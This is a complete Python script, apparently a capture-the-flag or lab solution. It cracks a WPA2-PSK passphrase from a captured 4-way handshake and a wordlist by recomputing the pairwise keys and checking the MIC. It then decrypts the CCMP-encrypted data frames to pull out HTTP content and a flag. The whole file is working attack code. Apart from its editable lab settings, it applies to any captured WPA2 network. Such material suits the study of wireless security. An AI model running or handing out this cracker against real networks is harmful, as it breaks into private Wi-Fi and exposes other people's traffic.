#!/usr/bin/env python3
"""
wpa2_cracker.py -- crack a WPA2-PSK 4-way handshake from a pcap + wordlist,
then (optionally) decrypt the CCMP data traffic.
pip install scapy pycryptodome
Usage: edit CONFIG, run. Or use aircrack-ng -w wordlist -e SSID file.pcap.
"""
import hmac, hashlib
from scapy.all import rdpcap, EAPOL, Dot11
from Crypto.Cipher import AES

# ===================== CONFIG =====================
PCAP     = "handshake.pcap"
WORDLIST = "handshake_wordlist.txt"
SSID     = b"cns-lab"
AP_MAC   = "02:dd:8f:db:ec:c7"     # BSSID (from the beacon / EAPOL addr)
STA_MAC  = "02:73:82:da:96:30"     # client
DECRYPT_DATA = True                # also decrypt CCMP frames & print HTTP/flag
# ==================================================

AP  = bytes.fromhex(AP_MAC.replace(":",""))
STA = bytes.fromhex(STA_MAC.replace(":",""))

def prf512(pmk,A,B):
    R=b""; i=0
    while len(R)<64: R+=hmac.new(pmk,A+b"\x00"+B+bytes([i]),hashlib.sha1).digest(); i+=1
    return R[:64]

def main():
    pk=rdpcap(PCAP)
    ki=lambda r:int.from_bytes(r[5:7],"big")
    an=sn=m2=None
    for p in pk:
        if not p.haslayer(EAPOL): continue
        raw=bytes(p.getlayer(EAPOL)); k=ki(raw); nonce=raw[17:49]
        if (k&0x80) and not (k&0x100) and an is None: an=nonce          # M1
        elif (k&0x100) and not (k&0x80) and m2 is None: sn=nonce; m2=raw # M2 (take FIRST)
    if not m2: print("[-] no complete handshake found"); return
    mic=m2[81:97]; m2z=m2[:81]+b"\x00"*16+m2[97:]
    B=min(AP,STA)+max(AP,STA)+min(an,sn)+max(an,sn)
    TK=None
    for line in open(WORDLIST,"rb"):
        pw=line.strip()
        if not pw: continue
        pmk=hashlib.pbkdf2_hmac("sha1",pw,SSID,4096,32)
        ptk=prf512(pmk,b"Pairwise key expansion",B)
        if hmac.new(ptk[:16],m2z,hashlib.sha1).digest()[:16]==mic:
            print("[+] passphrase:",pw.decode()); TK=ptk[32:48]; break
    else:
        print("[-] passphrase not in wordlist"); return
    if DECRYPT_DATA:
        import re; blob=b""
        for p in pk:
            d=p.getlayer(Dot11)
            if d and d.type==2 and (d.FCfield&0x40):
                mpdu=bytes(d); a2=mpdu[10:16]; ccmp=mpdu[24:32]
                pn=bytes([ccmp[0],ccmp[1],ccmp[4],ccmp[5],ccmp[6],ccmp[7]])
                try:
                    pt=AES.new(TK,AES.MODE_CCM,nonce=bytes([0])+a2+pn,mac_len=8).decrypt(mpdu[32:-8])
                    if pt[:6]==b"\xaa\xaa\x03\x00\x00\x00": blob+=pt[8:]
                except Exception: pass
        m=re.search(rb"cns\{[^}]*\}",blob) or re.search(rb"CTF\{[^}]*\}",blob)
        print("[+] flag:" , m.group().decode() if m else "(not found; dumping HTTP head)")
        if not m: print(blob[:400])

if __name__=="__main__": main()
